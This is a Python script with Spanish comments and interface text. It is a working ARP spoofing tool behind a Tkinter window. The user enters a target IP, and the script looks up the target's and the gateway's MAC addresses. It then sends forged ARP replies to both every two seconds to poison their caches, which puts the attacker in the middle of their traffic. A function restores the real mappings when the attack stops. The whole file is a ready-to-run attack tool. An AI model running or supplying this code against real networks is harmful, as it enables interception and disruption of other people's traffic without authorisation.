import threading
import time
import tkinter as tk
from tkinter import scrolledtext
import uuid
import netifaces
from scapy.all import ARP, Ether, send, srp


#Optimizado para ejecutar desde Linux, se recomienda ejecutar con privilegios de administrador para evitar problemas de permisos al enviar paquetes ARP.
#Nota: En Windows puede presentar fallar al identificar la interfaz de red y obtener la MAC del atacante, se recomienda ejecutar en Linux para un mejor rendimiento.
gws = netifaces.gateways()
default_gateway = gws['default'][netifaces.AF_INET]

ip_puerta_enlace = default_gateway[0]
interfaz = default_gateway[1]
addrs = netifaces.ifaddresses(interfaz)
mac_atacante = addrs[netifaces.AF_LINK][0]['addr']
print(f"MAC del atacante: {mac_atacante}")
print(f"Gateway: {ip_puerta_enlace}")



ataque_en_curso = False

def obtener_mac(ip):
    solicitud_arp = ARP(pdst=ip)
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    paquete = ether / solicitud_arp
    resultado = srp(paquete, timeout=2, verbose=0)[0]
    for enviado, recibido in resultado:
        return recibido.hwsrc
    

def restaurar_conexion(ip_objetivo):
    mac_objetivo = obtener_mac(ip_objetivo)
    mac_puerta = obtener_mac(ip_puerta_enlace)
    if mac_objetivo and mac_puerta:
        paquete_arp_objetivo = ARP(pdst=ip_objetivo, hwdst=mac_objetivo, psrc=ip_puerta_enlace, hwsrc=mac_puerta, op=2)
        paquete_arp_puerta = ARP(pdst=ip_puerta_enlace, hwdst=mac_puerta, psrc=ip_objetivo, hwsrc=mac_objetivo, op=2)
        send(paquete_arp_objetivo, verbose=0)
        send(paquete_arp_puerta, verbose=0)
        print(f"Conexión restaurada para {ip_objetivo}")
    else:
        print(f"No se pudo restaurar la conexión para {ip_objetivo}")
    
def spoofing_arp(ip_objetivo, widget_salida):
    global ataque_en_curso
    mac_objetivo = obtener_mac(ip_objetivo)
    if not mac_objetivo:
        widget_salida.insert(tk.END, f"No se pudo obtener la MAC de {ip_objetivo}\n")
        return
    
    widget_salida.insert(tk.END, f"MAC del objetivo {ip_objetivo}: {mac_objetivo}\n")   
    
    try:
        respuesta_arp_objetivo = ARP(pdst=ip_objetivo, hwdst=mac_objetivo, psrc=ip_puerta_enlace, op=2)
        respuesta_arp_puerta = ARP(pdst=ip_puerta_enlace, hwdst=obtener_mac(ip_puerta_enlace), psrc=ip_objetivo, op=2)  

        while ataque_en_curso:
            send(respuesta_arp_objetivo, verbose=0)
            send(respuesta_arp_puerta, verbose=0)
            widget_salida.insert(tk.END, f"Enviando paquetes ARP falsos a {ip_objetivo} y {ip_puerta_enlace}\n")
            widget_salida.see(tk.END)
            time.sleep(2)
    except Exception as e:
        widget_salida.insert(tk.END, f"Error durante el ataque: {e}\n")
        restaurar_conexion(ip_objetivo)

def iniciar_spoofing():
    global ataque_en_curso
    ip_objetivo = entrada_ip.get()
    if ip_objetivo:
        widget_salida.delete(1.0, tk.END)
        ataque_en_curso = True # Iniciar el ataque
        hilo = threading.Thread(target=spoofing_arp, args=(ip_objetivo, widget_salida))
        hilo.start()

def detener_spoofing():
    global ataque_en_curso
    ataque_en_curso = False # Detener el ataque
    widget_salida.insert(tk.END, "Ataque detenido.\n")
    widget_salida.see(tk.END)

ventana = tk.Tk()
ventana.title("ARP Spoofing")

tk.Label(ventana, text="Ingrese la IP del objetivo:").pack(pady=5)
entrada_ip = tk.Entry(ventana, width=30)
entrada_ip.pack(pady=5)

boton_iniciar = tk.Button(ventana, text="Iniciar Spoofing", command=iniciar_spoofing)
boton_iniciar.pack(pady=5)

boton_detener = tk.Button(ventana, text="Detener Spoofing", command=detener_spoofing)
boton_detener.pack(pady=5)

widget_salida = scrolledtext.ScrolledText(ventana,width=50, height=15)
widget_salida.pack(pady=10)

ventana.mainloop()
